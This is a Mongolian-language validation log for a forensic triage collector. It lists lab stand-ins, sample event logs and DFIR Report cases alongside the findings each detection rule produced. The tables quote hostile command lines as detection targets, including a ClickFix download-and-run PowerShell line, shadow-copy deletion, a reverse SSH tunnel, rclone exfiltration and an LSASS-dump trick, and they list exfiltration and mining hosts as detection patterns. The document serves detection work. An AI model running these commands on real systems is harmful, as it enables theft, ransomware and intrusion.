| Finding | 16 | +8: HKCU дахь Winlogon `Shell`, `Userinit` (T1547.004-1, -2), WDigest (T1112-3), `ms-settings` handler (T1548.002-3, -4, -5), `RunOnceEx` (T1547.001-2), Startup хавтас дахь script (T1547.001-4, өмнө нь зөвхөн тайланд) |
| Зөвхөн тайланд | 4 | Байхгүй файл болон `calc.exe` руу чиглэсэн Run key (T1547.001-1, T1112-2), `cmd.exe` ажиллуулдаг scheduled task (T1053.005-1, -2) |
| Алдсан, шалгалт дутуу | 7 | Winlogon `Notify` (T1547.004-3, Windows XP-ийн механизм, орхисон), AMSI provider key (T1685-17), RDP port (T1021.001-2, -3), registry утгад хадгалсан encoded команд (T1027-3, T1059.001-10), `ProgramData` руу хуулсан `cmd.exe` (T1036-1): тус бүр олохоосоо илүү хуурамч дохионы зардалтай |
| Алдсан, олох юм үлдээгүй | 17 | Дээрхтэй адил |
| Тест Sandbox-д юу ч хийгээгүй | 16 | Дээрхтэй адил, мөн T1547.005-2: `Lsa\OSConfig`-д зөвхөн TrustedInstaller бичиж чаддаг тул тестийн бичилт administrator-оор ч унасан. Шалгалт түүнийг уншдаг; лабын stand-in W42 `Lsa`-г хэрэглэдэг |

Linux дээр T1548.003-3, -5 (`timestamp_timeout=-1`, `!tty_tickets`) зөвхөн тайлангаас Finding
болсон: 4 finding, 4 зөвхөн тайланд, бусад нь дээрхтэй адил.

### Хязгаар

Sandbox-д сүлжээ, Defender, domain байхгүй тул Windows тестийн дөрөвний нэг нь бичигдсэн
зүйлээ хийж чадаагүй. Тест бүр нэг удаа, дээд тал нь 20 секунд ажиллаж, хоёр дахь цуглуулалт
шууд дараа нь хийгдсэн тул тест өөрийнхөө араас цэвэрлэсэн зүйлийг олох боломжгүй байсан. Linux
тестүүд systemd, cron ажиллаагүй container-т ажилласан.

## Илрүүлэлтийн шат (1.17.0)

1.17.0-д нэмсэн шалгалт бүрд Sandbox-д нэг stand-in, W01-ээс W40-ийн суулгалтын ижил script-д.
Аль нь ч ажилладаггүй: тус бүр registry утга, текст файл, хэзээ ч эхлүүлдэггүй service, цэвэрлэсэн
лог эсвэл local account юм.

| ID | Техник | Stand-in | Үр дүн |
|---|---|---|---|
| W41 | T1547.004 | HKCU дахь Winlogon `Shell` | Finding (persistence, High) |
| W42 | T1547.005 | `Lsa` дахь DLL-гүй `tatarlabssp` security package | Finding (persistence, High: DLL байхгүй) |
| W43 | T1112 | WDigest `UseLogonCredential = 1` | Finding (persistence, High) |
| W44 | T1548.002 | HKCU доорх хоосон `DelegateExecute`-тэй `ms-settings\shell\open\command` | Finding (privesc, High) |
| W45 | T1547.001 | `Users\Public` дахь DLL-ийг нэрлэсэн `RunOnceEx\0001\Depend` | Finding (persistence, Review) |
| W46 | T1547.001 | Бүх хэрэглэгчийн Startup хавтас дахь `.vbs` | Finding (persistence, Review) |
| W47 | T1543.003 | Binary-ийн зам нь `cmd.exe /c echo`, хэзээ ч эхлүүлээгүй service | Finding (persistence, High, event 7045-аас) |
| W48 | T1685.005 | Application лог цэвэрлэгдсэн | Finding (eventlogs, High, Application болон System-ийг нэрлэсэн event 104) |
| W49 | T1098 | Administrators-д нэмсэн local account | Finding (users, Review, event 4732-оос, local account-ын жагсаалтаас нэрийг нь авсан) |

Эхний run W42-ыг алдсан бөгөөд буруу нь лабынх байсан: stand-in зөвхөн TrustedInstaller бичиж
чаддаг `Lsa\OSConfig` руу бичиж, алдаа нь баригдаагүй. Одоо `Lsa` руу бичдэг. Мөн эхний run 4732-ын
гишүүнийг ил SID-ээр харуулсан, учир нь Windows local гишүүнийг зөвхөн SID-ээр бүртгэдэг; одоо
finding түүнийг local account-ын жагсаалтаас нэрлэдэг. W05 service (1.10-аас) event 7045-д байхгүй,
учир нь W22 үүссэний дараа нь System логийг цэвэрлэдэг. `-All`-тай run 25 секунд үргэлжилсэн.

Defender ажилладаггүй Sandbox-д Defender-ийн шалгалтыг туршиж болохгүй. Хөгжүүлэгчийн ажлын
машин дээр 300 илрүүлэлтийн event (дээд хязгаар) уншиж, Defender-ийн quarantine хийсэн аюул, замыг
авсан арга хэмжээтэй нь нэрлэсэн; 7045-ын дүрэм тэнд суулгасан 65 service-ийн алинд нь ч таараагүй. Хоёр дахь туршилтын ажлын машин дээр 300 илрүүлэлтийн event 97 аюул болсон: Defender зогсоосон 88 нь одоо Review, зогсоож чадаагүй 9 нь (арга хэмжээний event-гүй 7, арга хэмжээ нь амжилтгүй болсон 2) одоо High бөгөөд хамгийн эхэнд жагсаагдана. 1.17.1-ээс өмнө тэнд гарсан арван finding бүгд зогсоосон аюулынх байсан.

## Бодит машин дээрх туршилт (1.17.3, 1.17.4-т засагдсан)

Ердийн хэрэглээний машинууд дээр, тус бүрийг нэг удаа нэвтэрсэн хэрэглэгчээр, нэг удаа elevated ажиллуулсан. Run бүр нэгээс хоёр минутад алдаагүй дууссан. Гурван алдаа олдож, энэ шатны дараа засагдсан: Java 8-ийн `{CAFEEFAC-...}` CLSID-ууд HKLM-ийн адил HKCU-д ч ижил server-тэйгээр бүртгэгдсэн байхад COM hijack-ийн дүрэм хоёрыг тулгадаггүй байсан тул мянга мянган High finding гарсан; `IEX` хэв маяг тоглоомын JavaScript дахь урт нэрийн дотор таарсан; програмыг хаадаг IFEO бичлэгийг програм эхлүүлдэг гэж тайлбарласан.

**Хөгжүүлэгчийн ажлын машин:** аль хэдийн байсан WSL2, Docker Desktop, Java, Go, VirtualBox, Android Studio дээр SQL Server Express, Oracle Database XE, Laravel төсөл (`composer create-project`, `vendor` доор 9,107 файл), `npm install` (`node_modules` доор 3,388 файл) нэмсэн. Тэдгээрийн алинаас нь ч High finding гараагүй; SQL Server хоёр Review finding гаргасан (Launchpad service-ийн аргумент, Backup Operators-д нэмсэн service SID), Oracle болон Laravel ямар ч finding гаргаагүй. SQL Server-ийн хоёр finding-ийг энэ шатны дараа зассан: ер бусын binary замын дүрэм одоо командын мөрийг бүхэлд нь биш, executable-ийг дүгнэдэг бөгөөд `S-1-5-80` service SID-ийг `NT SERVICE\name` болгон тайлж, service account гэж тэмдэглэдэг. Мөн `obfscan` хавтас бүрээс хамгийн шинэ 100 script файлыг л уншдаг байсан нь илэрсэн: шинэ `node_modules` файлууд өмнөх run-ы тэмдэглэсэн бүх script-ийг шахаж гаргасан. Одоо package-ийн модыг алгасаж, хязгаарыг хавтас бүрээр биш, дэд хавтас бүрээр хуваарилдаг.

## 1.17.4-ийн засварт зориулсан лабын шат

W01-ээс W49-ийн Windows Sandbox-ийн суулгалтын ижил script-д гурван stand-in нэмсэн, тус бүр ердийн хэрэглээний машин дээр олдсон алдаанд зориулагдсан:

| ID | Stand-in | Хүлээгдэж буй | Үр дүн |
|---|---|---|---|
| W50 | HKCU болон HKLM-д бүртгэгдсэн, хоёулаа ижил server-ийг нэрлэсэн 300 CLSID (Java 8-ийн хэлбэр) | COM finding гарахгүй | Гараагүй: тайланд "300 name the same server as the machine-wide one" |
| W51 | HKCU-ийн server нь HKLM-ээс ялгаатай нэг CLSID (`Users\Public`) | High | High |
| W52 | `node_modules` дахь 300, төслийн хавтас дахь 150 шинэ файлын ард байгаа Desktop дээрх хуучин `IEX` script | Finding | Review finding; `node_modules`-д ороогүй гэж нэрлэсэн |

Бусад 49 stand-in 1.17.0-ийн шатныхтай ижил үр дүн өгсөн. Хэрэглэгч тус бүрийн 4,026 CLSID бүртгэлтэй хөгжүүлэгчийн PC дээр 32 битийн PowerShell-ээр ажиллуулахад COM-ийн дүрэм юу ч гаргаагүй бөгөөд registry-ийн хоёр харагдацыг хоёуланг нь уншсан.

## ClickFix-ийн оролдлоготой машин (1.17.6, 1.17.7-д засагдсан)

ClickFix-ийн өгөөшний бай болж байсан, ердийн хэрэглээний Windows 10 машин дээр elevated эрхээр нэг удаа ажиллуулсан. Run алдаагүй дуусч, өгөөшнүүдийг олсон ч заримыг нь буруу уншсан.

| Хост дээр юу байсан бэ | 1.17.6 | 1.17.7 |
|---|---|---|
| Win+R-д бичсэн, RunMRU дахь `powershell iex(iwr <domain>/check -UseBasicParsing)` | Review | High: код татаж ажиллуулна |
| WebDAV `@SSL` share map хийж `rundll32` ажиллуулсан `conhost --headless cmd` мөр дээр илэрсэн, устгагдсан Defender `Trojan:Win32/SuspClickFix` | Review, ихэвчлэн хэвийн бүлэгт | Review, анхаарал шаардах: командын мөр аль хэдийн ажиллаж байсан |
| Гарын үсгийн client дээрх Defender `PUA:` (severity Low), арга хэмжээ нь `%%809` гэж бүртгэгдсэн | High | Review: арга хэмжээг дугаараас нь уншиж, Low-г High болгохгүй |
| Үндэсний цахим гарын үсгийн API-г хаасан hosts бичлэг | Review | Review, нэрийг төрийн/цахим гарын үсгийн үйлчилгээ гэж онцолсон |
| ProgramData-аас `.cmd` ажиллуулдаг scheduled task (албан бус activator) | гараагүй | Review |
| `deleted`: Recycle Bin-ийн 153 зүйл | 265 с, run-ы дөрөвний гурав | дээд тал нь 30 с, үлдсэнийг нь тоолсон |

Энэ төслийн сургамж: цэвэр машинуудаас бүрдүүлсэн ихэвчлэн хэвийн бүлэг бодит халдлагын ул мөрийг дүгнэлтийн доод хэсэгт оруулчихсан. Defender-ийн "зогсоосон" илрүүлэлт нь файл байсан үед л түүх болдог; командын мөр дээр бол халдагчийн команд аль хэдийн эхэлчихсэн гэсэн үг.

## Ердийн хэрэглээний өөр хоёр машин (1.17.9-д засагдсан)

Ердийн хэрэглээний хоёр Windows машиныг эзэд нь administrator эрхээр ажиллуулсан. Олдсон: хэрэглэгч тус бүрийн 4,208 CLSID-тэй profile дээр 7.75 минут үргэлжилсэн хэрэглэгчийн COM шалгалт, одоо .NET-ээр уншдаг (лабын 3,000 CLSID: 7.3 с); оффисын програмын нэг програмд зориулсан хэрэглэгчийн 23 COM бүртгэл 23 High болж гарсан, одоо нэг (`Group-ComHijack`, лабын stand-in W55); Win+R-д бичсэн 14 файлын share Review болж гарсан, одоо зөвхөн жагсаагддаг (W56); сонголтоор (QuickEdit) түр зогссон console-ыг удаан модуль гэж уншсан, одоо логт бичдэг. Тэр машинууд дээрх бодит сэжүүрүүд буюу Defender-ээс хасагдсан activator, Defender-т зөвшөөрүүлсэн эвдэрсэн installer, нууц үггүй account, холболтын түүхтэй remote-access хэрэгслүүд finding хэвээр үлдсэн.

## Event log-ийн жишээ: EVTX-ATTACK-SAMPLES (1.17.9)

Eventlogs модулийг нийтэд нээлттэй EVTX-ATTACK-SAMPLES цуглуулгын файл бүр дээр ажиллуулсан (ATT&CK-ийн шошготой 278 `.evtx`; GPL-3.0, энэ repository-ээс гадна хадгалсан; 2023-01-24-ний `4ceed2f` commit, 2026-12-20-нд SHA-256 нь `D46AC602147758ABA047B0276590A672F125EBDE8F7A61A757DD3580BE4A21AD` zip хэлбэрээр татсан). `Get-WinEvent`-ийг хостын логийн оронд файл руу чиглүүлсэн. Энэ нь илрүүлэлтийн түвшинг биш, event-ийн дүрмүүдийг хэмждэг: ихэнх жишээ нь лабын domain дээр бүртгэсэн ганц техник.

| | Файл |
|---|---|
| Sysmon лог (Tatar Sysmon уншдаггүй) | 192 |
| Tatar-ын уншдаг лог (Security, System, PowerShell, Defender, ...) | 86 |
| ... үүнээс finding гаргасан нь | 28 |

Гаргасан: лог цэвэрлэлт (1102, 104), Defender-ийн лог дахь Defender-ийн илрүүлэлт, shell ажиллуулахаар суулгасан service. Юу ч гаргаагүй 86-ын ихэнх нь Tatar-ын санаатайгаар дүгнэдэггүй event (5145 share-ийн хандалт, 4662 directory-ийн хандалт, 4624 нэвтрэлт, MSSQL болон BITS-ийн event): эдгээр нь Chainsaw, Hayabusa зэрэг event-log hunter-ийн ажил. Хоёр цоорхой бодит байсан бөгөөд засагдсан: image зам нь ил `cmd.exe` байгаа service (named pipe-аар эрх нэмэгдүүлэх жишээний гурван service-ийн хоёр), мөн 4104 script block-ийг командын мөрөнд аль хэдийн хэрэглэдэг текстийн шинж тэмдгээр (credential dump, encoded URL, ил public IP руу чиглэсэн URL) уншдаггүй байсан. Санаатайгаар дараа нь хийхээр үлдээсэн: obfuscation хийсэн script block (Emotet-ийн жишээ шиг мөр залгалт; gzip болон base64 payload) болон script block дахь MiniDumpWriteDump-аар бичсэн LSASS dump - тус бүр засвар биш, шинэ дүрэм.

## Event log-ийн жишээ, хоёр дахь шат (1.20.0)

Ижил аргаар (eventlogs модуль, `Get-WinEvent`-ийг файл бүр рүү чиглүүлсэн) хост дээр биш, зөвхөн Windows Sandbox дотор, энэ repo-оос гадуур хадгалсан гурван багц дээр ажиллуулсан: EVTX-ATTACK-SAMPLES-ийг дахин; hayabusa-sample-evtx цуглуулга (2026-12-31-ний zip, SHA-256 `e400dddc510aaf58b6cb16512a432856032f6d84708e9e5ef7ae8bd6de39623c`; доторх EVTX-ATTACK-SAMPLES-ийн хуулбарыг оруулаагүй); мөн хуурамч дохиог хэмжихэд NextronSystems evtx-baseline v0.8.5-ийн цэвэр Windows 11 болон Windows Server 2022 domain controller-ийн логууд (Apache-2.0; `win11-client.tgz` SHA-256 `6caab839...0ff0202`, `win2022-ad.tgz` `dde89557...b34ec1`), Tatar-ын уншдаг сувгуудаар хязгаарласан.

| Багц | Tatar уншдаг файл | Finding гаргасан | Юу харуулав |
|---|---|---|---|
| EVTX-ATTACK-SAMPLES | 86 | 32 (1.17.9 үед 28) | Түүнээс хойш нэмсэн дөрвөн дүрэм хүлээгдсэн газартаа ажилласан (MiniDumpWriteDump ба LSASS, 4104 дахь шахсан stager, shell ажиллуулдаг service, Administrators-д нэмэгдсэн бүртгэл); finding-ээ алдсан файл байхгүй |
| hayabusa: YamatoSecurity | 11 | 4 | Зөвхөн дээж бичсэн хүний үлдээсэн лог цэвэрлэлт (1102) |
| hayabusa: DeepBlueCLI | 21 | 18 | 4688 дахь stager, encoded командтай service, Metasploit psexec service, Invoke-Obfuscation script block |
| hayabusa: EVTX-to-MITRE-Attack | 260 | 43 | Голдуу лог цэвэрлэлт; мөн service, stager, LSASS dump, Defender-ийн илрүүлэлт, domain-ийн admin бүлгийн өөрчлөлт |
| Цэвэр Windows 11 (evtx-baseline) | 7 суваг | 1 файл, 2 Review | Суулгах үед Administrators-д нэмэгдсэн хоёр бүртгэл; High байхгүй |
| Цэвэр Windows Server 2022 DC (evtx-baseline) | 7 суваг | 0 | |

Цэвэр логоос нэг ч High finding гараагүй. Олон удаагийн амжилтгүй нэвтрэлтийг (4625 x 2000) sessions модуль гаргадаг бөгөөд үүнийг хоёр дахь богино run баталсан (Review). Алдсан, бодит цоорхой: Kerberoasting (4769) ба AS-REP roasting (4768), Zerologon (4742), тодорхой credential-ээр хийсэн password spray (4648), PowerShell 2.0 руу буулгалт (event 400), RDP session hijack (4778), Bits-Client лог дахь BITS job, 4688 дахь PowerSploit-ийн командын мөр, Invoke-Obfuscation-ийн encoding горим. Ихэнх нь domain controller-ийн event бөгөөд feature freeze-ийн дараа DC модуль хийхэд оролт болно; тус бүр нарийвчлалын gate-ээр дамжина.

## Очих газар, WSL, Linux stand-in лаб (1.24.0)

**Очих газар.** Өөрөө утга агуулдаг host нэрийг (mining pool, Telegram bot API, нэргүй paste болон файл байршуулах сайт, tunnel endpoint, Tor) Windows-ийн DNS cache болон Linux-ийн shell түүхээс, mining pool-ийн порт болон Tor listener-ийг холболтын хүснэгтээс тулгадаг. Нэг тохиолдлын хүснэгт (`telegram.org`, `notpastebin.com`, `mypool.com` зэрэг төстэй нэрсийг оролцуулсан 22 нэр) хоёр хувилбарыг ижил хариунд барьдаг. Ердийн Windows desktop дээрх run эдгээр дүрмээс юу ч гаргаагүй. Windows Sandbox-д W73 (`api.telegram.org`-ийг DNS cache-д оруулдаг hosts мөр) `WIN-NET-EXFIL-SITE`, W74 (127.0.0.1:9050 дээрх listener) `WIN-NET-TOR` гаргасан.

**WSL.** Хэрэглэгчийн бүртгэсэн distro-г registry-ээс уншдаг; хэрэглэгчийн өөрийн хавтаснаас гадна хадгалсан нь Review, WSL 1-ийн shell түүхийг text дүрмээр шалгадаг. WSL 2-ийн `ext4.vhdx`-ийг нээхгүй бөгөөд run үүнийг тэмдэглэнэ. Ubuntu болон Docker Desktop-ийн distro-г Windows-ийн тавьдаг газарт суулгасан мөн тэр desktop дээр юу ч гараагүй, хоёр WSL 2-ийн файлын системийг уншаагүй гэж нэрлэсэн. Байршлын арван тохиолдол tests/Test-Wsl.ps1-д байна. Windows Sandbox-д W75 (түүхэндээ rclone мөртэй, ProgramData дор бүртгэсэн WSL 1 distro) `WIN-WSL-UNUSUAL-PATH` болон тэр түүхийн мөрийн exfiltration хэрэгслийн finding гаргасан.

**Linux stand-in лаб.** Устгаж болох Ubuntu 24.04 container-т root-оор хорин таван stand-in суулгаж, нэг удаа `--all` ажиллуулсан (22 секунд, exit 0):

| Stand-in | Үр дүн |
|---|---|
| cron-ийн татаж ажиллуулах, /tmp-ээс эхэлдэг cron, /dev/shm-ээс эхэлдэг systemd unit, `ld.so.preload`, bashrc-ийн татах мөр, нууц хавтас дахь XDG autostart | бүгд илэрсэн (`ld.so.preload` High) |
| sudoers NOPASSWD, хоёр дахь UID 0, /tmp дахь гүйцэтгэх файл, /usr/local/bin дахь бүх хэрэглэгч бичиж болох файл, hosts redirect | бүгд илэрсэн (UID 0 High) |
| kworker нэртэй програм, санах ойн файлаас ажилласан програм, reverse shell-ийн command line, алсын storage руу rclone, `ssh -R`, /tmp дахь chisel, sh эхлүүлсэн nginx, container доторх docker socket | бүгд илэрсэн (kworker, memfd, socket нь High) |
| shell түүх дэх HackBrowserData, base64 URL, mining pool, Telegram bot API; 9050 дээрх Tor listener | бүгд илэрсэн (HackBrowserData High) |
| Redis-ийн бичсэн `authorized_keys2` | эхний run-д **илрээгүй**: зөвхөн `authorized_keys`-ийг уншдаг байсан. Засаж, дахин ажиллуулахад High гарсан |

Засварын дараа 25-аас 25.

## Tunnel, халдлагад өртсөн сервер, SQL Server-ийн нэвтрэлт (1.23.0)

The DFIR Report-той тулгахад алдсан сүүлийн хоёр төрөл (tunnel; shell эхлүүлсэн сервер), мөн амжилтгүй SQL Server нэвтрэлт. Windows Sandbox-д W69-өөс W72 stand-in, дараа нь цэвэр Sandbox run; Linux дээр tests/test-linux-detections.sh дахь ажиллаж буй stand-in.

| Stand-in | Үр дүн |
|---|---|
| W69 PowerShell history дахь `cloudflared.exe service install <token>` | Review, `WIN-TEXT-TUNNEL` |
| W70 binary path нь `cloudflared.exe tunnel run`-ийг ажиллуулдаг, хэзээ ч эхлээгүй service | Review, `WIN-TEXT-TUNNEL` |
| W71 cmd.exe-г эхлүүлдэг, w3wp.exe нэртэй cmd.exe-ийн хуулбар | High, `WIN-PROC-SERVER-SHELL` |
| W72 public client-ээс ирсэн хорин таван 18456 event | High, `WIN-SQL-FAILED-LOGON` |
| Linux: command line нь `ssh -fN -R 9000:localhost:22` агуулсан sleeper | Review, `LNX-TEXT-TUNNEL` |
| Linux: sh эхлүүлдэг, nginx нэртэй bash-ийн хуулбар | Review, `LNX-PROC-SERVER-SHELL` |
| Хоёр хувилбарын хуваалцдаг tunnel-ийн command line (cloudflared, ngrok, plink, ssh, chisel, frp, нэрийг нь сольсон ligolo agent) | 8 тохиолдол, хоёуланд ижил хариу |
| `ssh-keygen -R`, энгийн ssh session, `cloudflared --version`, `ngrok version` | юу ч үгүй |

Windows-ийн дөрвөн stand-in бүгд хүлээгдсэн үр дүнг өгч, өмнөх stand-in-ууд өмнөхтэй ижил үр дүн өгсөн, алдаа гараагүй. Цэвэр Sandbox run нарийвчлалын суурийн хүрээнд үлдэж, шинэ дүрмүүдээс юу ч гаргаагүй. Ингэснээр тулгалтаас гарсан есөн төрөл бүгд хамрагдсан.

## Linux-ийн илрүүлэлт (1.22.0)

Linux хувилбар Windows-ийн гурван шалгалтыг гүйцэж, container-ийн шалгалт нэмэгдсэн. Linux container дээр (мөн push бүрт CI runner дээр), хор хөнөөлтэй юу ч ажиллуулдаггүй stand-in суулгаж хэмжсэн (tests/test-linux-detections.sh, tests/test-dualuse-tool.sh, tests/test-text-indicator.sh):

| Stand-in | Үр дүн |
|---|---|
| Command line нь `rclone copy /srv/data remote:bk --transfers 8` гэж уншигдах sleeper | Review, `LNX-TEXT-EXFIL-TOOL` |
| Нэг thread-ийнхээ нэрийг `kworker/0:9` болгосон Python процесс | High, `LNX-PROC-KTHREAD-SPOOF` (thread) |
| `/tmp` дахь `chisel` нэртэй хоосон файл | Review, `LNX-FILE-DUALUSE-TOOL` |
| Container доторх 666 mode-той `/var/run/docker.sock` socket | High, `LNX-CONTAINER-SOCK-INSIDE` |
| Windows хувилбартай хуваалцдаг, нэрийг нь сольсон ч rclone болон restic-ийн command line | 12 тохиолдол, хоёр хувилбарт ижил хариу |
| `rclone version`, `rsync`, `git init`, `cp -r backup` | юу ч үгүй |

Хяналтын run-ууд (энгийн sleeper, collector-ийн өөрийн процессын мод) шинэ юу ч гаргаагүй, 50 contract шалгалт болон өмнөх 40 илрүүлэлтийн шалгалт ижил үр дүн өгсөн. Ажиллаж буй container-ийн шалгалтад Docker-тэй хост хэрэгтэй бөгөөд ийм хост дээр хараахан ажиллуулаагүй. Socket-ийн шалгалт mode-ийг `stat`-аар уншдаг; ажиллаж буй container-ийн шалгалт daemon-оос `docker ps` болон `docker inspect`-ээр асуудаг; аль нь ч container-ийг өөрчилдөггүй.

## Domain controller болон бүртгэлийн халдлага (1.21.0)

Event log-ийн хоёр дахь шатанд алдсан гэж жагсаасан event-үүдийг дүрэм болгож, Windows Sandbox-д ижил аргаар (eventlogs болон sessions модуль, `Get-WinEvent`-ийг файл бүр рүү чиглүүлж) ажиллуулсан: hayabusa-ийн жишээ багцуудын (YamatoSecurity, DeepBlueCLI, EVTX-ATTACK-SAMPLES, EVTX-to-MITRE-Attack) 297 файл, мөн evtx-baseline-ийн цэвэр Windows 11 болон Server 2022 domain controller-ийн лог. Бүгд энэ repo-гоос гадна хадгалагддаг.

| Жишээ | Үр дүн |
|---|---|
| DCSync (replication эрхтэй 4662, хоёр багц) | High, `WIN-DC-DCSYNC` |
| Zerologon (ANONYMOUS LOGON-ийн хийсэн 4742, гурван файл) | High, `WIN-DC-ZEROLOGON` |
| Kerberos brute force болон хэрэглэгч тоолох (4768, 4771: нэг хаягаас 48 ба 22 бүртгэл) | High, `WIN-AUTH-SPRAY` |
| SMB password spray (нэг session-оос 41 бүртгэлийн 4648) | High, `WIN-AUTH-SPRAY` |
| 9 бүртгэлийн эсрэг Kerbrute маягийн spray | Review, `WIN-AUTH-SPRAY` |
| Kerberoasting (файл бүрт нэг RC4 ticket, гурван файл) | Review, `WIN-DC-KERBEROAST` |
| AS-REP roasting (файл бүрт нэг бүртгэл, гурван файл) | Review, `WIN-DC-ASREP` |
| Ганц Netlogon бүтэлгүйтэл (5805) | юу ч үгүй: гурав ба түүнээс дээш хэрэгтэй |
| Нэг бүртгэлийн эсрэг 2000 амжилтгүй нэвтрэлт | өмнөх амжилтгүй нэвтрэлтийн тооны finding, spray биш |
| Цэвэр Windows 11 болон Server 2022 DC-ийн лог | шинэ дүрмүүдээс юу ч үгүй |

Эхний run-аар FilterHashtable-ийн event талбарын түлхүүрүүд Windows PowerShell 5.1 дээр юу ч олдоггүй нь илэрсэн тул event талбараар шүүсэн query бүр хоосон буцаж байсан; release-ээс өмнө query-г XPath болгож сольж, run-ыг давтсан. Security log-ийг уншихад administrator хэрэгтэй; түүнгүйгээр ажиллуулахад эдгээр шалгалтыг шалгаагүй гэж тэмдэглэнэ. Domain controller биш хост дээр домэйны шалгалт coverage-ийн цоорхой биш, тайлангийн нэг мөр болно.

## Илрүүлэлтийн шат (1.20.0)

The DFIR Report-той тулгахад хамгийн олон удаа алдсан ул мөрийн төрлүүдийг дүрэм болгон нэмж, өмнөхтэй ижил аргаар хэмжсэн: Windows Sandbox-д найман шинэ stand-in (W61-ээс W68, хор хөнөөлгүй хуулбар болон хэзээ ч ажиллуулаагүй history мөр), дараа нь хуурамч дохиог шалгах цэвэр Sandbox run.

| Stand-in | Үр дүн |
|---|---|
| W61 `Documents\000` дахь NetScan нэрээрээ, тохиргооны файлтайгаа | Review, `WIN-FILE-DUALUSE-TOOL` (файл бүрт нэг) |
| W62 `C:\PerfLogs` дахь script; W63 ProgramData-ийн root дахь програм | Review, `WIN-FILE-STAGING` (хавтас бүрт нэг) |
| W64 PowerShell history дахь `vssadmin delete shadows` | High, `WIN-TEXT-RANSOM-PREP`, T1490 |
| W65 файлын жагсаалтыг backup хийж буй нэрийг нь сольсон restic | Review, `WIN-TEXT-EXFIL-TOOL`, T1567.002 |
| W66 Veeam-ийн өгөгдлийн сангаас уншсан credential | High, credential dump, T1555 |
| W67 Program Files дахь RustDesk | Review, RMM |
| W68 relay-ээр нэвтэрсэн мөртэй AnyDesk-ийн `ad_svc.trace` | Review, RMM history |

Найман бүгд хүлээгдсэн үр дүнг өгсөн; өмнөх stand-in-ууд өмнөхтэй ижил үр дүн өгсөн (60 finding, мөн 4 нь зөвхөн тайланд, мөн 4 нь илрээгүй), алдаа гараагүй. Цэвэр Sandbox run нарийвчлалын суурьтай ижил 4 finding гаргаж, шинэ дүрмүүдээс юу ч гаргаагүй. Ердийн хэрэглээний desktop дээр staging-ийн дүрэм эзнийх нь таван script бүхий `C:\temp`-ийг нэрлэсэн: халдагчид ашигладаг тул энэ хавтас жагсаалтад байгаа бөгөөд хөгжүүлэгчийн машин дээр Review болж харагдана.

## The DFIR Report-той тулгасан нь (1.20.0)

The DFIR Report-ийн арван нэгэн кейсийг (2023 оны 12-р сараас 2026 оны 12-р сар: INC, Akira, The Gentlemen, LockBit, Lynx, RansomHub, Nokoyawa, BlueSky ransomware, Lunar Spider, SectopRAT-ийн халдлага, KongTuke FileFix) халдлага бүр хост дээр юу үлдээснээр уншиж, ул мөр бүрийг Tatar-ын гаргадаг зүйлтэй тулгасан. Юуг ч дахин тоглуулаагүй; энэ нь хэрэгсэл ямар төрлийн ул мөрийг харахыг хэлдэг болохоос хэр олон удаа харахыг биш.

| Тайлангуудад харагдсан | Тайлан | Tatar |
|---|---|---|
| AppData, ProgramData, Users\Public-аас програм эхлүүлдэг Run key, scheduled task, Startup бичлэг | 7 | Гаргадаг (autostart дүрмүүд) |
| Shell, encoded эсвэл шахсан PowerShell, Meterpreter-ийн named pipe команд ажиллуулахаар суулгасан service | 4 | Гаргадаг (event 7045) |
| Event log цэвэрлэсэн (1102, 104) | 3 | Гаргадаг, High |
| Service болгон суулгасан AnyDesk, Atera, Splashtop | 5 | Гаргадаг (RMM) |
| Үүсгээд Administrators-д нэмсэн local бүртгэл | 3 | Гаргадаг |
| %TEMP%-ээс service болгон ачаалсан driver (BYOVD) | 1 | Гаргадаг, High |
| Run dialog-д буулгасан команд (FileFix) | 1 | Гаргадаг, High |
| Defender-ийн real-time protection унтраасан | 3 | Defender идэвхтэй бүтээгдэхүүн бол гаргадаг |
| PsExec | 3 | Гаргадаг |
| comsvcs.dll-ээр LSASS dump хийсэн, ordinal-ыг cmd.exe-ийн caret-аар бичсэн (`#+0000^24`) | 1 | **Алдсан; энэ шатанд засагдсан** (credential dump-ийн дүрмүүд текстийг cmd.exe-ийн ажиллуулдаг хэлбэрээр уншдаг болсон) |

Алдсан зүйлс, хэдэн тайланд гарснаар эрэмбэлэв. Эхний тав нь 1.20.0-д, зургаа ба долоо дахь нь 1.21.0-д, сүүлийн хоёр нь 1.23.0-д дүрэм болсон (дээрх шатуудыг үз):

1. Хэрэглэгчийн эсвэл staging хавтас дахь халдагчийн хэрэгслүүд нэрээрээ: SoftPerfect NetScan, AdFind, rclone болон Restic (ихэвчлэн нэрийг нь сольсон), NetExec, Advanced IP Scanner, SharpHound (9 тайлан).
2. Аль ч walk хамардаггүй staging хавтас дахь exe: `C:\ProgramData` өөрөө, `C:\Users\Public`, `C:\PerfLogs`, `C:\Intel`, `C:\temp` (7).
3. Командын мөр, 4104 эсвэл 4688 дахь шифрлэлтийн бэлтгэл: `vssadmin delete shadows`, `Win32_ShadowCopy`-г устгах, `wevtutil cl`, `ntds.dit`-ийг хуулах (4).
4. Каталогид байхгүй remote access хэрэгслүүд (SimpleHelp, RustDesk, GoTo Resolve), мөн алсын хаягийг хадгалдаг AnyDesk-ийн `ad_svc.trace` (4).
5. Veeam-ийн өгөгдлийн сангаас эсвэл `Veeam-Get-Creds`-ээр уншсан credential (3).
6. Domain controller-ийн event: Zerologon (5805, ANONYMOUS LOGON-ийн хийсэн 4742) болон DCSync (replication эрхтэй 4662) (3).
7. Public хаягаас амжилттай орсон RDP logon (4624, type 10) (2).
8. Tunnel: service болгосон `cloudflared`, серверээс хийсэн `ssh -R` (2).
9. Shell эхлүүлсэн web эсвэл өгөгдлийн сангийн сервер (java, sqlservr), мөн SQL Server-ийн амжилтгүй нэвтрэлт (18456) (2).

Загвараараа хүрэхгүй: LSASS handle, process injection, named pipe, timestomp нь Sysmon эсвэл санах ойн нотолгоо бөгөөд цуглуулагч үүнийг уншдаггүй; гаргасан өгөгдлийн хэмжээ болон C2 хаяг нь сүлжээний нотолгоо.

## Илрүүлэлтийн шат (1.18.0)

Шинэ дүрмүүдэд зориулсан дөрвөн stand-in Windows Sandbox-д, аль нь ч хор хөнөөлгүй: хэзээ ч
ажиллаагүй PowerShell-ийн түүхийн гурван мөр, мөн шахсан script нь зөвхөн нэг үг хэвлэдэг,
script-block logging асаалттай үед ажилласан нэг stager.

| ID | Техник | Stand-in | Үр дүн |
|---|---|---|---|
| W57 | T1059.001 | Нэг командад Base64 + Gzip + `iex`; задалсан script нэг үг хэвлэнэ | Finding (process, High, T1059.001 · T1027 · T1140), командад нэг удаа, түүнийг эхлүүлсэн script block-д нэг удаа |
